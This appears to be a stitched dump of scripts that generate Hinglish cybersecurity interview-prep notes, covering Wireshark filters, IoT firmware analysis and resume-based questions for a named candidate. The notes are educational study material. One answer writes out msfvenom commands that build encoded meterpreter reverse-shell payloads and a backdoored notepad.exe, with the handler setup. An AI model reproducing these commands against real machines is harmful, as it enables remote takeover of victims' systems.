# DNS specific
dns.qry.name contains "google"
dns.flags.response == 0     # DNS queries only

# SSL/TLS
ssl.handshake.type == 1     # Client Hello
ssl.handshake.type == 2     # Server Hello

# Frame length
frame.len > 1000
frame.len < 100

# Time filter
frame.time_relative > 10
```

---

## 🔷 Capture Filters (BPF Syntax)

**Note**: Capture filters real-time capture pe lagte hain, display filters capture ke baad.

```
# Host filter
host 192.168.1.1
src host 192.168.1.1
dst host 192.168.1.1

# Network filter
net 192.168.1.0/24

# Port filter
port 80
src port 443
dst port 53
portrange 1000-2000

# Protocol filter
tcp
udp
icmp
arp
not arp

# Combined
host 192.168.1.1 and port 80
tcp port 80 or tcp port 443
not port 22
```

---

## 🔷 Protocol Analysis by Layers

### Layer 1 - Physical (Frame)
```
Frame 1: 74 bytes on wire (592 bits)
    Arrival Time: Apr 17, 2026 18:30:45.123456
    Interface: eth0
    Frame Length: 74 bytes
```

### Layer 2 - Data Link (Ethernet)
```
Ethernet II
    Destination: 00:1a:2b:3c:4d:5e (Router MAC)
    Source: 00:5e:4d:3c:2b:1a (Your MAC)
    Type: IPv4 (0x0800)
```

### Layer 3 - Network (IP)
```
Internet Protocol Version 4
    Version: 4
    Header Length: 20 bytes
    Total Length: 60
    Identification: 0x1234
    Flags: 0x4000 (Don't Fragment)
    Time to Live: 64
    Protocol: TCP (6)
    Source: 192.168.1.100
    Destination: 142.250.185.78 (Google)
```

### Layer 4 - Transport (TCP/UDP)
```
Transmission Control Protocol
    Source Port: 54321
    Destination Port: 443 (HTTPS)
    Sequence Number: 1234567890
    Acknowledgment Number: 987654321
    Flags: 0x018 (PSH, ACK)
    Window Size: 640
    Checksum: 0x1234
    Urgent Pointer: 0
```

### Layer 7 - Application (HTTP)
```
Hypertext Transfer Protocol
    GET /index.html HTTP/1.1\\r\\n
    Host: www.example.com\\r\\n
    User-Agent: Mozilla/5.0\\r\\n
    Accept: text/html\\r\\n
    \\r\\n
```

---

## 🔷 Common Analysis Scenarios

### 1. HTTP Traffic Analysis

**Filter**: `http`

**What to Look For**:
- GET/POST requests
- Status codes (200, 404, 500)
- User-Agent strings
- Cookies
- Form data (passwords!)

**Right-click → Follow → HTTP Stream** se complete conversation dekh sakte ho.

---

### 2. DNS Analysis

**Filter**: `dns`

**What to Look For**:
- Domain queries
- Response codes
- CNAME records
- Suspicious domains

**Example**: Malware C2 (Command & Control) detection

---

### 3. TCP Handshake Analysis

**Filter**: `tcp.flags.syn == 1 || tcp.flags.syn == 1 && tcp.flags.ack == 1`

**Three-Way Handshake**:
```
Client → Server: SYN (Seq=0)
Server → Client: SYN, ACK (Seq=0, Ack=1)
Client → Server: ACK (Seq=1, Ack=1)
```

**Flags Check**:
- **SYN**: Connection start
- **ACK**: Acknowledgment
- **FIN**: Connection close
- **RST**: Connection reset
- **PSH**: Push data
- **URG**: Urgent data

---

### 4. ARP Analysis

**Filter**: `arp`

**ARP Request**:
```
Who has 192.168.1.1? Tell 192.168.1.100
```

**ARP Reply**:
```
192.168.1.1 is at 00:1a:2b:3c:4d:5e
```

**ARP Spoofing Detection**:
- Multiple MACs for same IP
- Gratuitous ARP flooding

---

### 5. SSL/TLS Analysis

**Filter**: `ssl` ya `tls`

**Handshake**:
1. Client Hello
2. Server Hello
3. Certificate
4. Key Exchange
5. Finished

**Decryption** (with private key):
1. Edit → Preferences → Protocols → TLS
2. RSA keys file add karo
3. Traffic decrypt hone lagega

---

## 🔷 Wireshark Features & Settings

### 1. Statistics Menu

```
Statistics → Conversations    # Who talked to whom
Statistics → Protocol Hierarchy  # Protocol distribution
Statistics → IO Graphs        # Traffic over time
Statistics → Flow Graph       # TCP flow visualization
Statistics → HTTP → Requests  # HTTP statistics
```

### 2. Expert Info

**Analyze → Expert Info**

Categories:
- **Chat**: Normal traffic
- **Note**: Interesting events
- **Warn**: Potential problems
- **Error**: Definite problems

### 3. Name Resolution

**View → Name Resolution**
- MAC address resolution
- Network name resolution
- Transport name resolution

### 4. Time Display Format

**View → Time Display Format**
- Date and Time of Day
- Seconds Since Epoch
- Seconds Since Previous Packet
- Seconds Since First Packet

---

## 🔷 Wireshark Interview Questions & Answers

### Q1: Display filter aur capture filter me kya difference hai?
**Answer**:
- **Capture Filter**: Real-time, BPF syntax, kernel level, performance impact less, can't change after capture
- **Display Filter**: Post-capture, Wireshark syntax, application level, flexible, can modify anytime

### Q2: Wireshark me TCP stream kaise follow karte hai?
**Answer**:
1. TCP packet select karo
2. Right-click → Follow → TCP Stream
3. Complete conversation dikhegi (client + server data)
4. ASCII/Hex/Coded views available
5. Save stream option

### Q3: Wireshark me encrypted traffic kaise analyze karte hai?
**Answer**:
1. **SSL Key Log File**: Browser se SSLKEYLOGFILE environment variable set karke keys capture karo
2. **Private Key**: Server ka private key import karo (RSA only, not ECDHE)
3. **Edit → Preferences → Protocols → TLS/SSL**
4. Key file path add karo
5. (Pre)-Master-Secret log filename set karo

### Q4: ARP spoofing Wireshark me kaise detect karte hai?
**Answer**:
1. `arp` filter lagao
2. Check for:
   - Multiple ARP replies for same IP
   - Gratuitous ARP (unsolicited)
   - MAC address changes
3. **Analyze → Expert Info** check karo
4. **Statistics → Conversations** me ARP check karo

### Q5: Wireshark me large pcap files handle kaise karte hai?
**Answer**:
1. **Ring Buffer**: Continuous capture with file rotation
2. **Capture Filters**: Only necessary traffic capture karo
3. **Split Files**: File size ya time based split
4. **Command Line**: `tshark` for headless processing
5. ** editcap**: Pcap edit/crop tool
6. **Filter before export**: Specific traffic export karo

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part10.md', 'w', encoding='utf-8') as f:
    f.write(content10)

print("Part 10 created successfully!")

---

## 20. Kimi/11.md

Source: Kimi/11.md


# Now creating the final part with Resume-based questions and Job Description specific questions

content11 = """# 11. RESUME-BASED QUESTIONS & INTERVIEW PREPARATION

## 🔷 Your Resume Analysis - Rishu Kumar

### Key Highlights from Your Resume:
1. **Education**: B.Tech CSE, Quantum University (2022-2026)
2. **Role**: VAPT Analyst, IoT Security Focus
3. **Experience**: 
   - Technical Support Assistant @ WebKarma
   - President & Cybersecurity Trainer @ CyberHunter Club
   - Network Security Intern @ Vapco Engineers
4. **Certifications**: CAP, Google Cybersecurity, EC-Council Netcat
5. **Achievements**: NCIIPC-AICTE Pentathon (Rank 11), DSCI Hackathon Finalist
6. **Projects**: DICE, PiGuard Pro, ChatPi Hub

---

## 🔷 Expected Questions from Your Resume

### Q1: DICE project ke baare me batao (AI-powered cybersecurity platform)

**Expected Answer**:
"DICE (Dynamic Intelligence Countermeasures Engine) ek AI-powered cybersecurity platform hai jo real-time intrusion detection karta hai. Isme maine Python use kiya hai backend ke liye aur machine learning algorithms implement kiye hain threat detection ke liye. Iska main feature hai 18% false positive reduction using anomaly detection algorithms. System network traffic analyze karti hai aur suspicious patterns detect karke alerts generate karti hai."

**Possible Follow-ups**:
- Kaunsa ML algorithm use kiya? (Answer: Isolation Forest ya Random Forest)
- Dataset kahan se liya? (Answer: KDD Cup 99, CICIDS2017)
- Real-time processing kaise kiya? (Answer: Stream processing with Kafka ya direct socket programming)

---

### Q2: PiGuard Pro me Raspberry Pi kaise use kiya?

**Expected Answer**:
"PiGuard Pro ek network security dashboard hai jo Raspberry Pi pe run karta hai. Ye 20+ devices monitor kar sakta hai real-time me. Maine Raspberry Pi ko as a network gateway configure kiya hai jisme traffic filtering aur monitoring capabilities hain. Python me Flask/Django use karke dashboard banaya hai jo real-time traffic statistics dikhata hai. Improved monitoring efficiency by 35% using optimized packet capture."

**Possible Follow-ups**:
- Packet capture kaise kiya? (Answer: Python scapy ya tcpdump)
- 35% efficiency kaise measure ki? (Answer: Resource utilization, response time)
- Kya specific attacks detect kar sakta hai? (Answer: ARP spoofing, port scanning)

---

### Q3: CyberHunter Club me aapne kya sikhaya?

**Expected Answer**:
"Maine CyberHunter Club me 100+ students ko ethical hacking, penetration testing, aur cybersecurity fundamentals sikhaye hain. Main topics include Linux basics, Metasploit framework, Nmap scanning, Burp Suite web testing, aur threat assessment. Maine 10+ workshops organize kiye jisme hands-on training di. Student participation 40% increase hua."

**Possible Follow-ups**:
- Koi specific CTF challenge create kiya? (Answer: Web exploitation, cryptography)
- Kaunsa Linux distribution use kiya? (Answer: Kali Linux)
- Students ko Metasploit kaise sikhaya? (Answer: Lab environment, vulnerable VMs)

---

### Q4: Vapco Engineers internship me kya kiya?

**Expected Answer**:
"Maine Vapco Engineers Pvt. Ltd. me Network Security Intern ki thi. Maine 50+ endpoints pe security assessments kiye aur 15+ critical vulnerabilities identify kiye. Security risks 20% reduce kiye mitigation strategies implement karke. Detailed security reports banayi jisme risk evaluations aur actionable recommendations the."

**Possible Follow-ups**:
- Kaunse tools use kiye? (Answer: Nessus, OpenVAS, Nmap)
- Critical vulnerabilities kaunsi thi? (Answer: Unpatched systems, weak passwords)
- Mitigation strategies kya thi? (Answer: Patching, hardening, segmentation)

---

### Q5: NCIIPC-AICTE Pentathon me kya kiya?

**Expected Answer**:
"Maine NCIIPC-AICTE Pentathon 2024 me participate kiya aur 500+ teams me se Rank 11 achieve kiya. Ye national level cybersecurity competition tha jisme web security, reverse engineering, forensics, aur cryptography challenges the. Main web exploitation aur forensics challenges solve karne pe focus karta tha."

**Possible Follow-ups**:
- Sabse difficult challenge kaunsa tha? (Answer: Advanced binary exploitation)
- Team composition kya thi? (Answer: 3 members - web, crypto, forensics)
- Preparation kaise ki? (Answer: CTF platforms - HackTheBox, TryHackMe)

---

### Q6: CAP (Certified AppSec Practitioner) certification me kya sikha?

**Expected Answer**:
"CAP certification se maine application security ke core concepts sikhe including OWASP Top 10 vulnerabilities, secure coding practices, web application testing methodologies. Isme practical approach tha jisme real-world scenarios pe focus tha."

**Possible Follow-ups**:
- OWASP Top 10 me se kaunsa vulnerability sabse common hai? (Answer: Injection, Broken Access Control)
- Secure coding me kya dhyan rakhte ho? (Answer: Input validation, parameterized queries)

---

## 🔷 Job Description Specific Questions

### IoT Security Focus Questions:

### Q1: IoT device me firmware extraction kaise karte hai?

**Answer**:
"Firmware extraction ke multiple methods hain:
1. **Manufacturer Website**: Official firmware download
2. **OTA Update Interception**: Network traffic capture karke firmware packets intercept karna
3. **UART/JTAG**: Serial console se direct access leke firmware dump karna
4. **SPI Flash Dumping**: Physical chip se direct read karna using programmer like CH341A
5. **Software Exploits**: RCE ya file read vulnerabilities se"

**Tools**: Binwalk, Firmadyne, flashrom, Bus Pirate

---

### Q2: PKI Token security testing kya hota hai?

**Answer**:
"PKI (Public Key Infrastructure) Token security testing me hum USB tokens aur smart cards ki security assess karte hain:

**Testing Areas**:
1. **Authentication**: PIN/Password brute force
2. **Cryptographic Implementation**: Weak algorithms check
3. **Side-Channel Attacks**: Power analysis, timing attacks
4. **Physical Security**: Tamper resistance
5. **Communication**: APDU command injection

**Tools**: OpenSSL, pkcs11-tool, pcsc_scan, Oscilloscope for side-channel"

---

### Q3: CCA-compliant cryptographic tokens kya hain?

**Answer**:
"CCA (Controller of Certifying Authorities) India ka regulatory body hai jo digital signatures regulate karti hai. CCA-compliant tokens:

**Requirements**:
1. FIPS 140-2 Level 2/3 certification
2. tamper-evident hardware
3. Secure key storage (keys export nahi hote)
4. Two-factor authentication
5. Indian IT Act 2000 compliance

**Common Vendors**: eMudhra, (n)Code Solutions, Safescrypt"

---

### Q4: IoT me UART communication kaise intercept karte hai?

**Answer**:
"UART (Universal Asynchronous Receiver-Transmitter) serial communication hai:

**Steps**:
1. **Identify Pins**: Multimeter se TX/RX/GND dhoondhna (usually 3-4 pins)
2. **Connect**: USB-to-TTL adapter se connect karna
3. **Baud Rate**: Common rates - 9600, 115200 (trial ya oscilloscope se)
4. **Terminal**: screen, minicom, ya PuTTY use karna
5. **Intercept**: Data sniff karna ya root shell lena

**Tools**: Bus Pirate, FT232RL, Logic Analyzer"

---

### Q5: Firmware me hardcoded credentials kaise dhoondhte hai?

**Answer**:
"Firmware analysis for hardcoded credentials:

**Methodology**:
1. **Extract Firmware**: Binwalk se filesystem extract karna
2. **String Search**: `strings` command se sensitive keywords search
3. **Config Files**: XML, JSON, INI files check karna
4. **Binary Analysis**: Ghidra/IDA se code reverse engineering
5. **Pattern Search**: Default passwords, API keys, certificates

**Common Locations**:
- /etc/passwd, /etc/shadow
- Configuration directories
- Hardcoded in binaries
- Environment variables"

---

### Q6: IoT device me secure boot bypass kaise possible hai?

**Answer**:
"Secure boot bypass techniques:

**Hardware**:
1. **Glitching**: Voltage/clock glitching se signature verification skip
2. **JTAG/Debug Ports**: Debug access se boot process control
3. **EEPROM Modification**: Boot flags modify karna
4. **Chip-off**: Flash chip remove karke direct read/write

**Software**:
1. **Bootloader Vulnerabilities**: Buffer overflow se arbitrary code
2. **Downgrade Attacks**: Old vulnerable firmware flash karna
3. **Signature Bypass**: Algorithm vulnerabilities exploit karna

**Tools**: ChipWhisperer, JTAGulators, Flash programmers"

---

## 🔷 Technical Deep Dive Questions

### Q1: Burp Suite me WebSockets kaise intercept karte hai?

**Answer**:
"Burp Suite WebSocket interception:

1. **Proxy → Options** me WebSocket settings check karo
2. **Intercept** tab me WebSocket messages bhi aati hain
3. **Repeater** me WebSocket messages modify karke bhej sakte ho
4. **Extensions**: 'WebSocket Turbo' ya 'WebSocket Client' use kar sakte ho

**Testing**:
- Message modification
- Authentication bypass
- Input validation testing
- DoS via message flooding"

---

### Q2: Wireshark me USB traffic kaise capture karte hai?

**Answer**:
"USB traffic capture in Wireshark:

**Linux**:
1. `modprobe usbmon` - USB monitoring module load
2. `lsusb` - Bus number check
3. Wireshark me `usbmonX` interface select
4. Specific device filter: `usb.device_address == 3`

**Use Cases**:
- USB device communication analysis
- HID (keyboard/mouse) sniffing
- Mass storage analysis
- Firmware update interception"

---

### Q3: Metasploit me custom payload kaise banate hai?

**Answer**:
"Custom payload creation:

**msfvenom**:
```bash
# Basic payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe > payload.exe

# Encoded payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -e x86/shikata_ga_nai -i 10 -f exe > encoded.exe

# Custom template
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -x notepad.exe -f exe > notepad_backdoor.exe
```

**Handler Setup**:
```
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.10
set LPORT 4444
exploit
```"

---

### Q4: Cryptographic side-channel attacks kya hain?

**Answer**:
"Side-channel attacks implementation details se information leak karte hain:

**Types**:
1. **Power Analysis**:
   - SPA (Simple): Direct power consumption observation
   - DPA (Differential): Statistical analysis
   
2. **Timing Analysis**:
   - Different operations ka different time
   - Key bits infer karna
   
3. **Electromagnetic**: EM emissions analyze karna
4. **Acoustic**: Sound se keystrokes/key bits
5. **Cache**: Cache access patterns se information

**Countermeasures**:
- Constant-time algorithms
- Random delays
- Power analysis resistant circuits
- Noise addition"

---

### Q5: Blockchain me smart contract vulnerabilities kya hain?

**Answer**:
"Smart contract vulnerabilities:

**Common Issues**:
1. **Reentrancy**: Recursive external calls (DAO hack)
2. **Integer Overflow/Underflow**: Arithmetic issues
3. **Access Control**: Missing authorization
4. **Front-running**: Transaction order manipulation
5. **Timestamp Dependence**: Block timestamp manipulation
6. **Unchecked External Calls**: Return value ignore

**Tools**: Mythril, Slither, Oyente, Remix IDE

**Prevention**: Checks-Effects-Interactions pattern, SafeMath library, formal verification"

---

## 🔷 Behavioral/Situational Questions

### Q1: Aapko ek IoT device diya gaya hai jiska koi documentation nahi hai. Aap approach kaise karoge?

**Answer**:
"My approach:

1. **Reconnaissance**:
   - Physical inspection (ports, chips, labels)
   - FCC ID se documentation search
   - Default credentials try karna

2. **Network Analysis**:
   - Nmap scan for open ports
   - Wireshark se traffic capture
   - Protocol identification

3. **Hardware Analysis**:
   - UART/JTAG pin identification
   - Multimeter se voltage check
   - Serial console access

4. **Firmware Analysis**:
   - If available, download and extract
   - Binwalk, strings, Ghidra se analysis

5. **Documentation**:
   - Findings document karna
   - Architecture diagram banana
   - Security assessment report"

---

### Q2: Aapne ek critical vulnerability find ki, par developer usse ignore kar raha hai. Kya karoge?

**Answer**:
"My approach:

1. **Evidence Collection**:
   - Detailed proof of concept
   - Impact assessment (CVSS score)
   - Exploitation video/screenshots

2. **Clear Communication**:
   - Business impact explain karna
   - Real-world attack scenarios
   - Compliance requirements (if any)

3. **Risk Assessment**:
   - Likelihood vs Impact matrix
   - Cost of breach vs cost of fix

4. **Escalation**:
   - Team lead ko inform karna
   - Security manager se discussion
   - Formal risk acceptance process

5. **Mitigation Suggestions**:
   - Alternative solutions suggest karna
   - Temporary workarounds
   - Timeline for permanent fix"

---

### Q3: Tight deadline me security testing kaise complete karoge?

**Answer**:
"My strategy:

1. **Risk-Based Prioritization**:
   - Critical/high risk areas pehle
   - OWASP Top 10 focus
   - Business critical functions

2. **Automation**:
   - Automated scanners use karna (Nessus, Burp Scanner)
   - Custom scripts for repetitive tasks
   - CI/CD integration

3. **Efficient Testing**:
   - Parallel testing where possible
   - Test cases optimize karna
   - Previous findings leverage karna

4. **Communication**:
   - Stakeholders ko realistic timeline batana
   - Partial results share karna
   - Critical issues immediate report

5. **Documentation**:
   - Real-time notes
   - Template use karna
   - Evidence automated capture"

---

## 🔷 Questions You Should Ask the Interviewer

1. "Team ka structure kya hai aur kis tarah collaborate karte hain?"
2. "IoT security testing ke liye kya specific tools/framework use karte hain?"
3. "Training period me kis tarah ka hands-on exposure milega?"
4. "Company PKI token testing ke liye kya specific requirements rakhti hai?"
5. "Career growth path kya hai Junior IoT Security Analyst role me?"
6. "Current team kis tarah ke IoT devices pe kaam kar rahi hai?"

---

## 🔷 Final Tips for Interview

### Do's:
- Resume pe likhi har cheez prepare karo
- Real-world examples do
- Agar nahi pata, honestly bolo aur sikhne ki willingness dikhayo
- Job description ke keywords use karo
- Questions poochho (interest dikhata hai)

### Don'ts:
- Bluff mat karo
- Over-technical terms unnecessarily mat use karo
- Previous employers criticize mat karo
- Salary discussion pehle se shuru mat karo

### Body Language:
- Eye contact maintain karo
- Confident baitho
- Active listening dikhayo
- Thank you bolo interview ke baad

---

**ALL THE BEST RISHU! 🚀**

**Tumhe ye job milni chahiye - tumhara resume strong hai aur preparation achhi hai!**

"""

with open('/mnt/kimi/output/Interview_Preparation_Part11.md', 'w', encoding='utf-8') as f:
    f.write(content11)

print("Part 11 created successfully!")
print("\n" + "="*50)
print("ALL FILES CREATED SUCCESSFULLY!")
print("="*50)
print("\nTotal 11 files created:")
for i in range(1, 12):
    print(f"  ✓ Interview_Preparation_Part{i}.md")

---

## 21. Kimi/table-1776432677636.csv

Source: Kimi/table-1776432677636.csv

CSV content:

```csv
File,Content
**Part1**,"Burp Suite Complete Guide (Proxy, Intruder, Repeater, etc.)"
**Part2**,"API Security & Testing (OWASP API Top 10, Postman)"
**Part3**,"IoT & Embedded Systems (MCU, Flash ROM/RAM, Secure Boot, Fast Boot)"
**Part4**,"Injection Attacks (SQLi, XSS, Command Injection, etc.)"
**Part5**,"Nmap Complete Guide (Switches, Stealth Scanning, NSE)"
**Part6**,"Networking Fundamentals (OSI Model, Ports, Devices, Layers)"
**Part7**,"Threading & Multithreading (Python, GIL, Synchronization)"
**Part8**,"Cyber Laws (IT Act 2000, IPC, GDPR, Reporting)"
**Part9**,"Security Devices (Firewall, IDS/IPS, Router, Switch, WAP)"
**Part10**,"Wireshark Deep Dive (Filters, Protocol Analysis, Features)"
**Part11**,Resume-Based Questions & Interview Tips
```

